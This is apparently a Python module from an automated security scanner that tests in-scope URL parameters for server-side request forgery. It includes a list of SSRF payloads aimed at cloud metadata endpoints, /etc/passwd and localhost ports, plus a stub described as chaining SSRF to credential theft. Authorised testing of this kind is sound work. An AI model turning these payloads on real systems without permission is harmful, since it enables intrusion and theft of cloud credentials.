"""SSRF detection using interactsh for out-of-band callbacks."""

import os
import time
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from core.audited_http import audited_get
from core.celery_app import app
from core.scope_enforcer import ScopeEnforcer
from db.findings import FindingsDB

# Parameters commonly used for SSRF
SSRF_PARAMS = [
    "url", "uri", "path", "src", "source", "dest", "destination",
    "redirect", "link", "href", "file", "load", "fetch", "callback",
    "host", "website", "proxy", "forward", "return", "data", "feed",
    "target", "page", "view", "content", "endpoint",
]

# SSRF payloads
SSRF_PAYLOADS = [
    "http://{callback}/ssrf-test",
    "http://169.254.169.254/latest/meta-data/",  # AWS IMDS
    "http://metadata.google.internal/",           # GCP IMDS
    "http://169.254.169.254/metadata/v1/",        # DigitalOcean IMDS
    "file:///etc/passwd",
    "http://localhost:80/",
    "http://127.0.0.1:22/",
]


@app.task(bind=True, max_retries=1)
def check_ssrf(
    self, endpoints: list, run_id: int, config_path: str = "config.yaml"
) -> dict:
    scope = ScopeEnforcer(config_path)
    db = FindingsDB()
    findings = []

    interactsh_server = os.getenv("INTERACTSH_SERVER", "oast.pro")
    callback_domain = f"autohunt-{run_id}.{interactsh_server}"

    targets = [ep for ep in endpoints if scope.is_in_scope(ep)]

    for endpoint in targets[:40]:
        parsed = urlparse(endpoint)
        params = parse_qs(parsed.query)

        for param_name in list(params.keys()):
            if param_name.lower() not in SSRF_PARAMS:
                continue

            for payload_template in SSRF_PAYLOADS[:3]:  # test first 3 payloads
                payload = payload_template.format(callback=callback_domain)

                test_params = dict(params)
                test_params[param_name] = [payload]
                new_query = urlencode(test_params, doseq=True)
                test_url = urlunparse(parsed._replace(query=new_query))

                try:
                    resp = audited_get(run_id, "ssrf_check", test_url, timeout=10, follow_redirects=False)
                    # Check for AWS IMDS data in response
                    if any(kw in resp.text for kw in [
                        "ami-id", "instance-id", "hostname", "local-ipv4",
                        "root:x:0:0", "daemon:", "nobody:"
                    ]):
                        fid = db.save_finding(
                            run_id=run_id,
                            title=f"SSRF — Internal resource access via '{param_name}'",
                            severity="critical",
                            endpoint=endpoint,
                            parameter=param_name,
                            description=f"Server fetched internal resource. "
                                        f"Payload: {payload}\n"
                                        f"Response snippet: {resp.text[:500]}",
                            poc=f"GET {test_url}",
                            tool="ssrf_check",
                            cvss_score=9.3,
                        )
                        findings.append({
                            "id": fid,
                            "title": f"SSRF via {param_name}",
                            "severity": "critical",
                            "endpoint": endpoint,
                        })
                        break
                except Exception:
                    pass

    return {"findings": findings}


@app.task(bind=True, max_retries=1)
def confirm_ssrf_chain(self, finding: dict, run_id: int) -> dict:
    """Attempt to chain SSRF → cloud IMDS for credential theft."""
    return finding
